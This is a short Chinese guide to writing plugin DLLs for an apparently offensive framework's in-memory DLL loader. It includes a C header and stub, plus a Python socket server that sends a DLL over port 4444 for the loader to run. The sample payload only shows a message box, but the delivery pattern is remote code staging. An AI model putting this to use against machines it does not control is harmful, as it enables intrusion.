在使用Purelove框架生成的dll_loader加载器中，可以自己编写dll文件来加载，dll的编写格式如下。
定义一个库文件,名字随意
testdll.h

```
#include <winsock2.h>
#include <stdio.h>
#include <Windows.h>  
#include <process.h>
#pragma comment(lib,"ws2_32.lib")

extern "C" {

#ifdef PURELOVE_EXPORTS
#define PURELOVE_API __declspec(dllexport)
#else
#define PURELOVE_API __declspec(dllimport)
#endif
   struct  sockClass
   {
	SOCKET sock;
	bool exec_flag = true;
   };
PURELOVE_API int Init(SOCKET sock);
}

```
然后需要编写DLL文件
test.c
```
#include "test.h"

extern "C" {
	/*DLL总执行函数*/
	PURELOVE_API int Init(SOCKET sock)
	{
		/*
		* DLL函数执行总体架构
		*/
		MessageBoxA(NULL,"test","test",NULL);
		return 0;
	}
}
```
以dll加载器win_memory_loader_x86模块为例子
在生成并运行后，需要如下代码发送dll

```
import socket
import time
import struct

def get_win_rple():
    #read dll
    dll_file = r"E://test.dll"
    try:
        f_data = open(dll_file,'rb')
        data = f_data.read()
    except:
        print "DLL File Reading Fail => " + dll_file
        return None,None
    dll_len = str(len(data))
    return dll_len,data
dll_len,data = get_win_rple()

sock =socket.socket(socket.AF_INET,socket.SOCK_STREAM)
sock.bind(('127.0.0.1',4444))
sock.listen(5)
addr,err = sock.accept()
addr.send(dll_len)
addr.send(data)

sock.close()
```
即可成功运行dll文件。